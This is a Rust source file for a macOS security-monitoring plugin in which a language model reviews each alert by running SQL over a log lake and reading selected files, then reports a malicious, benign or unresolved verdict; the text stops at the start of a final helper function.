//! `macos_review`: a second look at each alert, by a stronger model that can
//! query the lake. The judge reads a summary of a session's few minutes and
//! marks freely, so much of what it marks is ordinary work. This plugin sits
//! after `macos_verdicts`: for each alert it holds a conversation with the
//! inference node its config names (`model.chat`), which gets the brief in
//! ../review.md as the node's prompt, the alert, and two tools:
//!
//! - `query` runs the model's SQL on the lake (`lake.query`), as one table,
//!   `records`: a view over the lake's Parquet files for the `days` before
//!   the alert, a column for each field a question is likely to turn on
//!   ([`COLUMNS`]) and the record whole beside them, ending where the alert
//!   does (`settle_seconds` later), so a replay's review sees what a live one
//!   would. The SQL is written by a model that has just read whatever an
//!   attacker put in a command line, and `lake.query` lets a statement read
//!   the view and nothing else.
//! - `read_file` reads a file on this Mac as it is now, when the log gives a
//!   reason to: it was run, as a script or as a program that is no part of
//!   macOS, or the pack keeps it as an agent's
//!   settings, instructions, MCP servers or extensions or as something that
//!   runs later. What steers an agent or runs later does its work through
//!   what it says, which the log does not hold. A file the pack keeps as
//!   credentials or as an agent's transcripts is refused by its path (the
//!   pack's own rules, ../../src/paths.rs), whatever the log says of it, and
//!   so is a link to one, or to a file the log gives no reason to read. The tool is offered when the
//!   plugin's config sets `files: true`, and its `data` is the directory the
//!   log's paths are under (`/`), which the plugin reads at `/data`; what is
//!   read goes to the model.
//! - `report` gives the answer.
//!
//! Each alert goes on with `review` (`verdict`: malicious, benign or
//! unresolved, with `explanation` and `check`), the SQL the model ran, its turns
//! in order (`steps`: the reasoning it showed, each query or file it asked
//! for and the start of what came back) and what the review took. A review that fails (the model's content filter stops
//! it, which what an attack leaves in a log can set off; no report within
//! the queries allowed; tangent stopping) is an `error` in `review`, and the
//! alert stands.
//!
//! The lake has an alert's own records once its sink has written them,
//! sealed in a file or not. The config holds each alert a few seconds by
//! grouping: `group_by` an alert's session and window, `expire_after_ms` the
//! wait. A grouped plugin has workers of its own, so a review that takes
//! minutes holds up neither the capture nor the judge. A review that finds
//! the lake without the alert's last records tells the model, and the record
//! is marked `early`.

wit_bindgen::generate!({
    path: ".tangent/wit",
    world: "processor",
    generate_all,
});

/// The pack's own rules for which files matter, and how: the ones the
/// `macos` plugin marks records by.
#[allow(dead_code)]
#[path = "../../src/paths.rs"]
mod paths;

use exports::tangent::logs::mapper::{Guest, Meta, Pred, Selector};
use paths::Group;
use serde_json::{json, Map, Value};
use tangent::logs::log::{Logview, Scalar};
use tangent::logs::{config, lake, model, state};

struct Component;

export!(Component);

/// Characters of one query's result the model is shown, at the most: less
/// when the review has less room left ([`Room`]).
const RESULT_LIMIT: usize = 12_000;
/// Tokens of the model's context a review keeps clear for its answer: a
/// report, or the next question.
const REPLY_TOKENS: u64 = 2_000;
/// The part of the model's context, in hundredths, a review fills before its
/// oldest results are put away ([`put_away`]), and the part it is brought
/// down to. Over the first, a result's share of what is left is less than
/// [`RESULT_LIMIT`] characters come to in a context of 32,768 tokens; the
/// second is far enough under it that putting away is done once in several
/// turns and not in each, since each time the model reads again all that
/// follows the first result put away.
const FULL: u64 = 70;
const ROOMY: u64 = 50;
/// A result of fewer characters is not put away: what would stand for it is
/// as long.
const SMALL: usize = 300;
/// How long a context size learned from a refusal is kept: a day, so a
/// server started again with more is not held to less for long.
const CONTEXT_TTL_MS: u64 = 24 * 60 * 60 * 1000;
/// Rows of one query's result, and characters of one cell as the lake is
/// asked for it: more than the model is shown of one ([`CELL_START`],
/// [`CELL_END`]), since the end of a cell is found by reading to it.
/// The most of a result or a file a step keeps for whoever reads the review.
const STEP_LIMIT: usize = 1500;
const ROWS: u32 = 500;
const CELL: u32 = 100_000;
/// Characters of a long cell the model is shown, from its start and from its
/// end: a record whole or a long command line is cut between them, and the
/// `query` tool says so. What a long command line does is as often at its
/// end as at its start.
const CELL_START: usize = 1500;
const CELL_END: usize = 500;
const QUERY_MS: u32 = 30_000;
/// Bytes of a file the model is shown.
const READ_LIMIT: usize = 20_000;
/// What the model is told of `read_file`, when it has it.
const FILES_BRIEF: &str = include_str!("../../review-files.md");

/// The SQL that writes path column `$col` as an alert does, a home as `~`
/// and /Users/Shared as it is (the pack's `paths::home`), so a path copied
/// from the alert finds its records.
macro_rules! tilde {
    ($col:literal) => {
        concat!(
            "CASE WHEN ",
            $col,
            " LIKE '/Users/Shared/%' THEN ",
            $col,
            " ELSE regexp_replace(",
            $col,
            ", '^/Users/[^/]+/', '~/') END"
        )
    };
}

/// The table: a column's name, the SQL that makes it from the lake's columns
/// (../lake.yaml), and what the model is told it holds.
const COLUMNS: &[(&str, &str, &str)] = &[
    ("ts", "ts",
     "when, in UTC; null for the rare record the lake could not read into columns, which has only `record` and is in \
      the table whatever its time"),
    ("event", "event",
     "`exec` (a program started), `open`, `close`, `create`, `rename`, `unlink` (a file), `connect` (a network \
      connection opened), `prompt` (what an AI coding agent was asked), or a rarer Endpoint Security \
      event as it came (`btm_launch_item_add`, a login item added; `tcc_modify`, a privacy permission changed)"),
    ("session", "\"session\"['id']", "the session the record belongs to: `session.id` in the alert"),
    ("entry", tilde!("\"session\"['entry']"),
     "the session's entry point, a home written `~` as in the alert's `session.entry`"),
    ("turn", "\"session\"['turn']", "in an agent's session, when the turn the record is part of began"),
    ("piece", "\"session\"['window']",
     "the few minutes of the session the record was summed up with: `session.window` in the alert"),
    ("pid", "process['pid']", "the process that acted"),
    ("ppid", "process['ppid']", "its parent"),
    ("program", tilde!("process['path']"), "its program's path, a home written `~` as in the alert"),
    ("script", "process['name']",
     "for an interpreter (a shell, node, Python, bun) running a file, its name and the file, written from `~`: \
      `python ~/tools/sync.py`"),
    ("signer", "process['signer']", "its code-signing identity"),
    ("team", "process['team']",
     "its Developer ID team; null for an ad hoc or absent signature and for macOS's own programs"),
    ("platform", "process['platform']", "whether it is part of macOS"),
    ("tty", "process['tty']", "its terminal; null when no person typed it"),
    ("parents", "parents",
     "a list: the programs above it, nearest first, each with the start of its arguments; ends at `/sbin/launchd`, \
      at `(unknown)` where the log cannot say, or at `…` when the chain is longer; `array_to_string(parents, ' < ')` \
      is the chain as text"),
    ("responsible", "responsible", "the app macOS holds responsible for it, when that is another program"),
    ("args", "exec['args']", "`exec`: the command line, a list (long ones are cut)"),
    ("command", "array_to_string(exec['args'], ' ')", "`exec`: the command line as one string, to search with LIKE"),
    ("cwd", "exec['cwd']", "`exec`: the working directory"),
    ("env", "json_get_json(record, 'exec', 'env')",
     "`exec`: the few environment variables kept, those that steer a program, as JSON text; the rest are never stored"),
    ("file", "file", "file events: the file, its path in full where the alert writes a home as `~`"),
    ("renamed_from", "\"from\"", "`rename`: the name it had"),
    ("access", "access", "`open`: `read` or `write`"),
    ("modified", "modified", "`close`: whether it was written"),
    ("host", "\"connect\"['host']", "`connect`: the name the TLS hello or a DNS answer gave"),
    ("dst", "\"connect\"['dst']", "`connect`: the address"),
    ("port", "\"connect\"['port']", "`connect`: the port"),
    ("prompt", "prompt['text']",
     "`prompt`: the text typed; when `record->'prompt'->>'headless'` is `true`, the text sent by what started the agent \
      (`claude -p`, the Agent SDK), a person at a terminal or a program"),
    ("facts", "_facts",
     "a struct of marks the pack made, null when not set: which kept group a file is in (`credentials`, `persistence`, \
      `agent_settings`, `agent_instructions`, `agent_mcp`, `agent_state`, `agent_extensions`), `scratch_program` \
      (the program or its script is in /tmp, a cache, Downloads or node_modules), `unsigned`, `steering_env`, \
      `rename_over`; read one as `facts['credentials']`"),
    ("record", "record",
     "the whole record, as JSON text, for what has no column: `record->>'key'`, `record->'detail'->>'key'`, \
      `json_get_str(record, 'a', 'b')`"),
];

/// The tools the model is given: `read_file` only when `files`.
fn tools(files: bool) -> Value {
    let mut tools = all_tools();
    if !files {
        if let Some(t) = tools.as_array_mut() {
            t.retain(|t| t["name"] != "read_file");
        }
    }
    tools
}

fn all_tools() -> Value {
    json!([
        {
            "name": "query",
            "description": "Run one SQL statement (Apache DataFusion's SQL) on the `records` table and get the result as a \
                            table. A result over 12,000 characters, or over the room this review has left, is an error that shows none of it and says how many rows it has and which columns are largest, and of a cell over 2,000 characters you are shown the start and the end, with which characters between them are not shown (`substr(column, 1501, 2000)` reads on from there), \
                            so select the columns you need and filter, group or limit. \
                            A list is indexed from 1 (`args[1]`), tested with `array_has(args, 'x')`, and does not cast \
                            to text: use `array_to_string`. Write a time whole, `'2026-03-02T10:05:00Z'`, and name \
                            each GROUP BY column. `->` and `->>` read JSON text: \
                            `env->>'HTTPS_PROXY' IS NOT NULL`.",
            "parameters": {"type": "object", "properties": {"sql": {"type": "string"}}, "required": ["sql"]},
        },
        {
            "name": "read_file",
            "description": "Read a file on this Mac as it is now, which may not be as it was at the event: its size, when it \
                            last changed, and its text. Only a file the log gives a reason to read: one that was run (a script, or a program that is \
                            no part of macOS, of which you get the text found in it), or \
                            one the pack keeps as an agent's settings, instructions, MCP servers or extensions, or as \
                            something that runs later (a login item, a hook, a shell's rc file, a git config). Credentials \
                            and an agent's transcripts are refused.",
            "parameters": {"type": "object", "properties": {"path": {"type": "string"}}, "required": ["path"]},
        },
        {
            "name": "report",
            "description": "Give your answer on the alert. This ends the review.",
            "parameters": {
                "type": "object",
                "properties": {
                    "explanation": {"type": "string",
                                    "description": "What happened and who caused it, in a few sentences, naming the records it rests on."},
                    "verdict": {"type": "string", "enum": ["malicious", "benign", "unresolved"]},
                    "check": {"type": "string",
                              "description": "When the verdict is malicious or unresolved: what the owner should check or undo first."},
                },
                "required": ["explanation", "verdict"],
            },
        },
    ])
}

/// A time as the alert gives it, in UTC (`2026-03-02T10:05:00.123Z`), to the
/// second, as SQL can cast it; None when it is not one, a time with another
/// offset included. Only digits and the marks of a time pass, so it is safe
/// inside a statement.
fn sql_time(t: &str) -> Option<String> {
    let (s, rest) = (t.get(..19)?, t.get(19..)?);
    let shaped = s.bytes().enumerate().all(|(i, b)| match i {
        4 | 7 => b == b'-',
        10 => b == b'T',
        13 | 16 => b == b':',
        _ => b.is_ascii_digit(),
    });
    let fraction = rest.strip_suffix('Z')?;
    let utc = fraction.is_empty()
        || fraction
            .strip_prefix('.')
            .is_some_and(|f| !f.is_empty() && f.bytes().all(|b| b.is_ascii_digit()));
    (shaped && utc).then(|| format!("{s}+00:00"))
}

/// `at` (from [`sql_time`]) as a timestamp in a statement.
fn sql_timestamp(at: &str) -> String {
    format!("arrow_cast('{at}', 'Timestamp(Millisecond, Some(\"+00:00\"))')")
}

/// The `records` view over table `table`: the columns, for the `days` up to
/// `until` (from [`sql_time`]) and `settle` seconds past it. A record whose
/// time the lake could not read has none to be left out by, and stays.
fn view(table: &str, until: &str, days: u64, settle: u64) -> String {
    let cols: Vec<String> = COLUMNS
        .iter()
        .map(|(name, sql, _)| format!("{sql} AS {name}"))
        .collect();
    let end = format!(
        "{} + INTERVAL '{} seconds'",
        sql_timestamp(until),
        settle + 1 // the alert's last second whole
    );
    format!(
        "SELECT {} FROM {table} WHERE ts IS NULL OR (ts <= {end} AND ts >= {end} - INTERVAL '{days} days')",
        cols.join(", ")
    )
}

/// The static reference shared across every review: how `read_file` works
/// (when offered) and the `records` table's columns. Sent as a leading system
/// message so every review starts with the same text, which a server that
/// keeps a prompt's start reads once.
fn reference(files: bool) -> String {
    let guide: Vec<String> = COLUMNS
        .iter()
        .map(|(name, _, says)| format!("- `{name}`: {says}"))
        .collect();
    let columns = format!("The `records` table's columns:\n\n{}", guide.join("\n"));
    if files {
        format!("{}\n\n{columns}", FILES_BRIEF.trim_end())
    } else {
        columns
    }
}

/// The first user message: what the table holds for this review, and the alert.
fn first_message(alert: &Value, held: &Value) -> String {
    let at = |k: &str| {
        held.get(k)
            .map(Value::to_string)
            .unwrap_or_else(|| "null".into())
    };
    // the lake seals a file minutes after its records: a review that began
    // before then (tangent stopping, a replay ending) has not the alert's last
    let early = if held["whole"] == true {
        ""
    } else {
        " It does not yet hold the alert's last records, which were not written when this review began: \
         if the answer turns on them, the verdict is `unresolved`."
    };
    format!(
        "The `records` table holds {} records, from {} to {}.{early}\n\nThe alert:\n\n{alert}",
        at("n"),
        at("first").trim_matches('"'),
        at("last").trim_matches('"'),
    )
}

/// What is wrong with a `report`, or None.
fn checked(answer: &Value) -> Option<&'static str> {
    let explanation = answer
        .get("explanation")
        .and_then(Value::as_str)
        .unwrap_or("");
    if explanation.trim().is_empty() {
        return Some("`explanation` is missing");
    }
    match answer.get("verdict").and_then(Value::as_str) {
        Some("malicious" | "benign" | "unresolved") => None,
        None => Some(
            "`verdict` is missing: it is a field of its own, one of malicious, benign, unresolved",
        ),
        _ => Some("`verdict` is one of malicious, benign, unresolved"),
    }
}

/// A query's result as the model is shown it, and whether it is one: a result
/// over [`RESULT_LIMIT`], or over the `share` of the review's room a result
/// may take (in tokens, where the model's context size is known), is not
/// shown in part, the query is an error that says what of it is large
/// ([`large`]) and how to ask for less.
fn shown(text: String, share: Option<u64>) -> (String, bool) {
    if text.trim().is_empty() {
        return ("(no rows)".into(), true);
    }
    let total = text.chars().count();
    let most = RESULT_LIMIT.min(most(&text, total, share));
    if total > most {
        return (
            format!(
                "error: the result is {total} characters and the most shown is {most}, so none of it is shown. {}Ask again for less: only the columns you need, a part of a long one (`substr`), fewer rows (a narrower WHERE, a LIMIT), or a count",
                large(&text)
            ),
            false,
        );
    }
    (text, true)
}

/// The cells of a table's line: what lies between its bars, the line's ends
/// included. A bar inside a cell is written `\\|` and ends none.
fn bars(line: &str) -> Vec<&str> {
    let (mut cells, mut from, mut escaped) = (Vec::new(), 0, false);
    for (i, c) in line.char_indices() {
        if c == '|' && !escaped {
            cells.push(&line[from..i]);
            from = i + 1;
        }
        escaped = c == '\\';
    }
    cells.push(&line[from..]);
    cells
}

/// What of a result's table is large, as a sentence for the error that
/// shows none of it: how many rows it has (tangent's count of them, and how
/// many were read where that is fewer), and the one or two columns with the
/// most characters, so that the model knows whether to ask for fewer rows or
/// for less of a column. Nothing when the text is no table.
fn large(table: &str) -> String {
    let mut lines = table.lines().filter(|line| line.starts_with("| "));
    let Some(heading) = lines.next() else {
        return String::new();
    };
    let mut columns: Vec<(&str, usize)> = bars(heading)
        .iter()
        .map(|name| (name.trim(), 0))
        .collect();
    let mut read = 0usize;
    for line in lines {
        read += 1;
        for (column, cell) in columns.iter_mut().zip(bars(line)) {
            column.1 += cell.trim().chars().count();
        }
    }
    // tangent's last line: `(700 rows; the first 500 shown: ...)`
    let rows = table
        .lines()
        .last()
        .and_then(|line| line.strip_prefix('(')?.split(' ').next()?.parse().ok())
        .filter(|rows| *rows > read)
        .map_or_else(
            || format!("{read} rows"),
            |rows: usize| format!("{rows} rows, of which {read} were read"),
        );
    columns.retain(|(name, _)| !name.is_empty());
    columns.sort_by_key(|(_, chars)| std::cmp::Reverse(*chars));
    let largest = match columns[..] {
        [] => return format!("It has {rows}. "),
        [(name, chars)] => format!("`{name}` ({chars} characters)"),
        [(name, chars), (next, fewer), ..] => {
            format!("`{name}` ({chars} characters), then `{next}` ({fewer})")
        }
    };
    format!("It has {rows}, and its largest column is {largest}. ")
}

/// The most characters of `text` (`total` of them) a `share` of tokens has
/// room for: all of them, or where the text is more tokens than the share,
/// the share at this text's characters to a token, to the hundred below.
fn most(text: &str, total: usize, share: Option<u64>) -> usize {
    let size = tokens(text);
    match share {
        Some(share) if size > share => (total as u64 * share / size) as usize / 100 * 100,
        _ => total,
    }
}

/// A result's table with each long cell cut in its middle: its first
/// [`CELL_START`] characters, which characters are not shown, and its last
/// [`CELL_END`]. A cell is what lies between two bars ([`bars`]); the
/// characters are counted in the cell as the table writes it, which is the
/// value's own count but for a line end or a bar in it.
fn cells(table: &str) -> String {
    let cell = |cell: &str| {
        let text = cell.trim();
        let total = text.chars().count();
        if total <= CELL_START + CELL_END {
            return cell.to_string();
        }
        let at = |n: usize| text.char_indices().nth(n).map_or(text.len(), |(i, _)| i);
        format!(
            " {} …[characters {} to {} are not shown]… {} ",
            &text[..at(CELL_START)],
            CELL_START + 1,
            total - CELL_END,
            &text[at(total - CELL_END)..]
        )
    };
    table
        .split('\n')
        .map(|line| match line.starts_with("| ") {
            true => bars(line).into_iter().map(cell).collect::<Vec<_>>().join("|"),
            false => line.to_string(),
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// `text` cut at [`STEP_LIMIT`], for a step.
fn kept(text: &str) -> String {
    match text.char_indices().nth(STEP_LIMIT) {
        None => text.to_string(),
        Some((cut, _)) => format!(
            "{}\n[cut: {} more characters]",
            &text[..cut],
            text[cut..].chars().count()
        ),
    }
}

/// One turn of a review as it is kept: the reasoning the model showed
/// (`thinking`) and what it said beside its calls (`said`), each only when
/// there was some, and each call with what it was given back, cut.
fn step(reply: &Value, calls: &[Value], results: &[Value]) -> Value {
    let mut step = Map::new();
    for (key, from) in [("thinking", "thinking"), ("said", "text")] {
        let text = reply[from].as_str().unwrap_or("").trim();
        if !text.is_empty() {
            step.insert(key.into(), json!(kept(text)));
        }
    }
    let did: Vec<Value> = calls
        .iter()
        .zip(results)
        .map(|(call, result)| {
            let mut did = Map::new();
            did.insert("tool".into(), call["name"].clone());
            for key in ["sql", "path"] {
                if let Some(given) = call["arguments"].get(key) {
                    did.insert(key.into(), given.clone());
                }
            }
            // a report is the review's answer, which the record has whole
            if call["name"] != "report" || result["error"] == true {
                did.insert(
                    "result".into(),
                    json!(kept(result["text"].as_str().unwrap_or(""))),
                );
            }
            if result["error"] == true {
                did.insert("failed".into(), json!(true));
            }
            Value::Object(did)
        })
        .collect();
    if !did.is_empty() {
        step.insert("calls".into(), json!(did));
    }
    Value::Object(step)
}

/// What a review took.
#[derive(Default)]
struct Took {
    calls: u64,
    failed_queries: u64,
    /// the files the model was shown
    files: Vec<String>,
    /// results put away to make room
    put_away: u64,
    input_tokens: u64,
    cache_read_tokens: u64,
    cache_write_tokens: u64,
    output_tokens: u64,
}

impl Took {
    fn add(&mut self, usage: &Value) {
        let n = |k: &str| usage.get(k).and_then(Value::as_u64).unwrap_or(0);
        self.input_tokens += n("input_tokens");
        self.cache_read_tokens += n("cached_input_tokens");
        self.cache_write_tokens += n("cache_creation_input_tokens");
        self.output_tokens += n("output_tokens");
    }

    fn json(&self) -> Value {
        json!({"calls": self.calls, "failed_queries": self.failed_queries, "files": self.files,
               "put_away": self.put_away,
               "input_tokens": self.input_tokens, "cache_read_tokens": self.cache_read_tokens,
               "cache_write_tokens": self.cache_write_tokens, "output_tokens": self.output_tokens})
    }
}

/// What a query asked a second time is answered with, in place of its result.
const ASKED: &str = "You have run this query already, and what it gave is above. Ask a different one, or call `report`.";
/// What a result is replaced with when the conversation, with it, is more
/// than the model reads.
const NO_ROOM: &str = "error: this result is not shown: with it, this review is longer than you can read. Call `report` with what you have.";

/// About how many tokens a model reads `text` as, counted by what a
/// character is: ASCII letters in a row, from one capital to the next, are a
/// token for every four; a digit is one; a space is none, and any other ASCII
/// character half of one; a character outside ASCII is two. Prose comes out
/// somewhat over what a tokenizer counts and hex and digits as counted, which
/// is the side to be wrong on.
fn tokens(text: &str) -> u64 {
    let word = |letters: u64| letters.div_ceil(4) * 4;
    // in quarters of a token
    let (mut quarters, mut letters, mut lower) = (0, 0, false);
    for c in text.chars() {
        if c.is_ascii_alphabetic() {
            if lower && c.is_ascii_uppercase() {
                quarters += word(letters);
                letters = 0;
            }
            letters += 1;
            lower = c.is_ascii_lowercase();
            continue;
        }
        quarters += word(letters);
        letters = 0;
        quarters += match c {
            '0'..='9' => 4,
            ' ' => 0,
            c if c.is_ascii() => 2,
            _ => 8,
        };
    }
    (quarters + word(letters)).div_ceil(4)
}

/// The size of the model's context, in tokens, where a refusal says it:
/// llama.cpp's `"n_ctx":32768`, or OpenAI's "maximum context length is
/// 32768 tokens". Nothing else tells this plugin the size: `model.chat`
/// gives a turn's `usage` and no limit.
fn context_size(error: &str) -> Option<u64> {
    ["n_ctx\":", "n_ctx\\\":", "maximum context length is "]
        .iter()
        .find_map(|before| {
            let rest = &error[error.find(before)? + before.len()..];
            let digits: String = rest
                .trim_start()
                .chars()
                .take_while(char::is_ascii_digit)
                .collect();
            digits.parse().ok().filter(|n| *n > 0)
        })
}

/// How much of the model's context a review has filled, in tokens: what the
/// model counted for the last turn (`usage`: the whole prompt, and what it
/// wrote) and an estimate ([`tokens`]) of what has been added since.
/// `context` is the size, where a refusal has told it ([`context_size`]).
struct Room {
    context: Option<u64>,
    used: u64,
}

impl Room {
    /// A turn was taken: `usage` is its count, and `said` what it added when
    /// the reply carries no count.
    fn turn(&mut self, usage: &Value, said: &Value) {
        let n = |k: &str| usage.get(k).and_then(Value::as_u64).unwrap_or(0);
        match n("input_tokens") {
            0 => self.used += tokens(&said.to_string()),
            read => self.used = read + n("output_tokens"),
        }
    }

    /// Tokens left for results, the answer's ([`REPLY_TOKENS`]) kept clear;
    /// None while the context's size is not known.
    fn left(&self) -> Option<u64> {
        Some(self.context?.saturating_sub(REPLY_TOKENS + self.used))
    }

    /// Makes room by putting older results away ([`put_away`]), the oldest
    /// first: down to [`ROOMY`] of a context whose size is known, and else
    /// (`refused`: the model would not read the conversation, and did not
    /// say how much it reads) half of the turns that have some. Whether any
    /// were.
    fn make(&mut self, messages: &mut [Value], took: &mut Took, refused: bool) -> bool {
        // the turns with a result that can be put away
        let whole = |messages: &[Value]| {
            messages[..messages.len().saturating_sub(1)]
                .iter()
                .filter(|m| {
                    m["results"]
                        .as_array()
                        .into_iter()
                        .flatten()
                        .filter_map(|r| r["text"].as_str())
                        .any(|t| t.chars().count() >= SMALL && !t.starts_with(PUT_AWAY))
                })
                .count()
        };
        let mut turns = match self.context {
            Some(_) => usize::MAX,
            None if refused => whole(messages).div_ceil(2),
            None => 0,
        };
        let before = took.put_away;
        while turns > 0
            && self
                .context
                .is_none_or(|context| self.used * 100 > context * ROOMY)
        {
            let Some((freed, n)) = put_away(messages) else {
                break;
            };
            self.used = self.used.saturating_sub(freed);
            took.put_away += n;
            turns -= 1;
        }
        took.put_away > before
    }

    /// Whether the review has filled [`FULL`] of a context whose size is
    /// known.
    fn full(&self) -> bool {
        self.context
            .is_some_and(|context| self.used * 100 > context * FULL)
    }

    /// The most one result may take: half of what is left, so that no one
    /// result ends the review and each later one has less.
    fn share(&self) -> Option<u64> {
        Some(self.left()? / 2)
    }
}

/// How a result put away begins.
const PUT_AWAY: &str = "[put away to make room: ";

/// Puts away the results of the oldest turn that has some still whole: each
/// over [`SMALL`] is replaced by a line that says what it was (its rows or
/// its characters) and that it can be had again. The call that asked for it
/// stays, as all the model said does, and so do the alert and the results
/// the model was last given, which it has not read. The tokens this freed
/// and how many results; None when nothing is left to put away.
fn put_away(messages: &mut [Value]) -> Option<(u64, u64)> {
    let older = messages.len().saturating_sub(1);
    for message in &mut messages[..older] {
        let (mut freed, mut n) = (0, 0);
        for result in message
            .get_mut("results")
            .and_then(Value::as_array_mut)
            .into_iter()
            .flatten()
        {
            let text = result["text"].as_str().unwrap_or("");
            let chars = text.chars().count();
            if chars < SMALL || text.starts_with(PUT_AWAY) {
                continue;
            }
            let stub = if result["name"] == "read_file" {
                format!("{PUT_AWAY}{chars} characters of the file. Read it again if you need it.]")
            } else {
                let rows = text.lines().filter(|l| l.starts_with('|')).count();
                format!(
                    "{PUT_AWAY}this result had {} rows, {chars} characters. Run the query again if you need it.]",
                    rows.saturating_sub(2)
                )
            };
            freed += tokens(text).saturating_sub(tokens(&stub));
            n += 1;
            result["text"] = json!(stub);
        }
        if n > 0 {
            return Some((freed, n));
        }
    }
    None
}

/// Whether the result `sql` last gave has been put away, so that asking it
/// again is no repeat: `answered` is each query run with where its result is,
/// the message and the place in it.
fn is_put_away(sql: &str, answered: &[(String, usize, usize)], messages: &[Value]) -> bool {
    answered
        .iter()
        .rev()
        .find(|(asked, _, _)| asked.trim() == sql.trim())
        .and_then(|(_, message, result)| messages.get(*message)?["results"][*result]["text"].as_str())
        .is_some_and(|text| text.starts_with(PUT_AWAY))
}

/// Whether the model refused the conversation for its length: by the code
/// OpenAI's API gives and servers that speak it repeat, or by the error
/// type llama.cpp's server gives in its place.
fn too_long(error: &str) -> bool {
    error.contains("context_length_exceeded") || error.contains("exceed_context_size_error")
}

/// Takes back the results the model was last given, each for [`NO_ROOM`];
/// false when the conversation does not end in results.
fn withdraw(messages: &mut [Value]) -> bool {
    let Some(results) = messages
        .last_mut()
        .and_then(|last| last.get_mut("results"))
        .and_then(Value::as_array_mut)
    else {
        return false;
    };
    for result in results {
        result["text"] = json!(NO_ROOM);
        result["error"] = json!(true);
    }
    true
}

/// The model's review of one alert: its report or `{"error"}`, the SQL it
/// ran, what it took, and its turns in order ([`step`]). `converse` is one turn with the model (the request
/// and the reply as `model.chat` has them); `run_query` the model's SQL on
/// the view, the text to show and whether it ran. `read`, a path's text and
/// whether it was read, is the `read_file` tool, left out when None; a read
/// counts against `max_queries` as a query does, and so does a query asked
/// a second time, which is not run. Once they are spent only `report` is
/// offered. A review that has filled most of the model's context, or that
/// the model refuses for its length, has its older results put away
/// ([`put_away`]) and goes on; when there are none to put away, the results
/// it was last given are withdrawn and it reports on the rest.
/// `context` is the size of the model's context in tokens where it is known,
/// and is set when a refusal tells it: with it, a result is held to a share
/// of the room the review has left ([`Room`]).
#[allow(clippy::too_many_arguments)]
fn review(
    alert: &Value,
    held: &Value,
    max_queries: usize,
    alert_with_prompt: bool,
    context: &mut Option<u64>,
    mut run_query: impl FnMut(&str) -> (String, bool),
    mut read: Option<&mut dyn FnMut(&str) -> (String, bool)>,
    mut converse: impl FnMut(&Value) -> Result<Value, String>,
) -> (Value, Vec<String>, Took, Vec<Value>) {
    let guide = reference(read.is_some());
    let first = first_message(alert, held);
    let tools = tools(read.is_some());
    let only_report: Vec<&Value> = tools
        .as_array()
        .map(|t| t.iter().filter(|t| t["name"] == "report").collect())
        .unwrap_or_default();
    let mut messages = if alert_with_prompt {
        vec![
            json!({"role": "system", "text": format!("{guide}\n\n{first}")}),
            json!({"role": "user", "text": "Review the alert."}),
        ]
    } else {
        vec![
            json!({"role": "system", "text": guide}),
            json!({"role": "user", "text": first}),
        ]
    };
    let mut took = Took::default();
    let mut ran: Vec<String> = Vec::new();
    let mut steps: Vec<Value> = Vec::new();
    // queries and reads asked for, which `max_queries` bounds together
    let mut spent = 0;
    let mut nudged = 0;
    let mut withdrawn = false;
    let mut room = Room {
        context: *context,
        used: tokens(&json!([messages, tools]).to_string()),
    };
    // each query run and where its result is: the message, the place in it
    let mut answered: Vec<(String, usize, usize)> = Vec::new();
    while (took.calls as usize) < max_queries + 6 {
        if room.full() {
            room.make(&mut messages, &mut took, false);
        }
        let request = if spent >= max_queries {
            json!({"messages": messages, "tools": only_report})
        } else {
            json!({"messages": messages, "tools": tools})
        };
        let reply = match converse(&request) {
            Ok(reply) => reply,
            Err(e) => {
                // a refusal that tells the context's size: the next review
                // knows its room from the start
                if let Some(size) = context_size(&e) {
                    room.context = Some(size);
                    *context = Some(size);
                }
                if too_long(&e) {
                    // it is over, whatever the estimate says
                    room.used = room.used.max(room.context.unwrap_or(0));
                    if room.make(&mut messages, &mut took, true) {
                        continue;
                    }
                }
                if too_long(&e) && !withdrawn && withdraw(&mut messages) {
                    withdrawn = true;
                    spent = max_queries;
                    if let Some(step) = steps.last_mut() {
                        step["withdrawn"] = json!(true);
                    }
                    continue;
                }
                return (json!({"error": e}), ran, took, steps);
            }
        };
        took.calls += 1;
        took.add(&reply["usage"]);
        room.turn(&reply["usage"], &reply["message"]);
        if reply["message"].is_null() {
            return (
                json!({"error": "the model gave an empty turn"}),
                ran,
                took,
                steps,
            );
        }
        messages.push(reply["message"].clone());
        let calls = reply["calls"].as_array().cloned().unwrap_or_default();
        let mut results = Vec::new();
        for call in &calls {
            let given = &call["arguments"];
            let last = "\n\nThat was the last query. Call `report` with what you have.";
            let (text, ok) = match (call["name"].as_str(), &mut read) {
                // a report beside queries was written before their results
                (Some("report"), _) if calls.len() > 1 => (
                    "Call `report` on its own, once you have read your queries' results."
                        .to_string(),
                    false,
                ),
                (Some("report"), _) => match checked(given) {
                    None => {
                        steps.push(step(&reply, &calls, &[json!({})]));
                        return (given.clone(), ran, took, steps);
                    }
                    Some(wrong) => (wrong.to_string(), false),
                },
                (Some("query"), _) | (Some("read_file"), Some(_)) if spent >= max_queries => (
                    "No queries are left. Call `report` with what you have.".to_string(),
                    false,
                ),
                (Some("query"), _) => {
                    let sql = given.get("sql").and_then(Value::as_str).unwrap_or("");
                    spent += 1;
                    let asked = ran.iter().any(|asked| asked.trim() == sql.trim());
                    let (mut text, ok) = if asked && !is_put_away(sql, &answered, &messages) {
                        (ASKED.to_string(), false)
                    } else {
                        ran.push(sql.to_string());
                        answered.push((sql.to_string(), messages.len(), results.len()));
                        let (text, ok) = match run_query(sql) {
                            (text, true) => shown(text, room.share()),
                            failed => failed,
                        };
                        took.failed_queries += u64::from(!ok);
                        (text, ok)
                    };
                    if spent == max_queries {
                        text.push_str(last);
                    }
                    (text, ok)
                }
                (Some("read_file"), Some(read)) => {
                    let path = given.get("path").and_then(Value::as_str).unwrap_or("");
                    spent += 1;
                    let (mut text, ok) = read(path);
                    if ok {
                        took.files.push(path.to_string());
                    }
                    if spent == max_queries {
                        text.push_str(last);
                    }
                    (text, ok)
                }
                _ => (
                    "There is no such tool: call one of those you were given.".to_string(),
                    false,
                ),
            };
            room.used += tokens(&text);
            results
                .push(json!({"id": call["id"], "name": call["name"], "text": text, "error": !ok}));
        }
        steps.push(step(&reply, &calls, &results));
        if calls.is_empty() {
            if reply["stop"] == "length" || nudged >= 2 {
                break;
            }
            nudged += 1;
            messages.push(json!({"role": "user", "text": "Answer by calling `report`."}));
        } else {
            messages.push(json!({"role": "user", "results": results}));
        }
    }
    (
        json!({"error": "the model gave no report"}),
        ran,
        took,
        steps,
    )
}

/// A string as SQL writes one.
fn literal(text: &str) -> String {
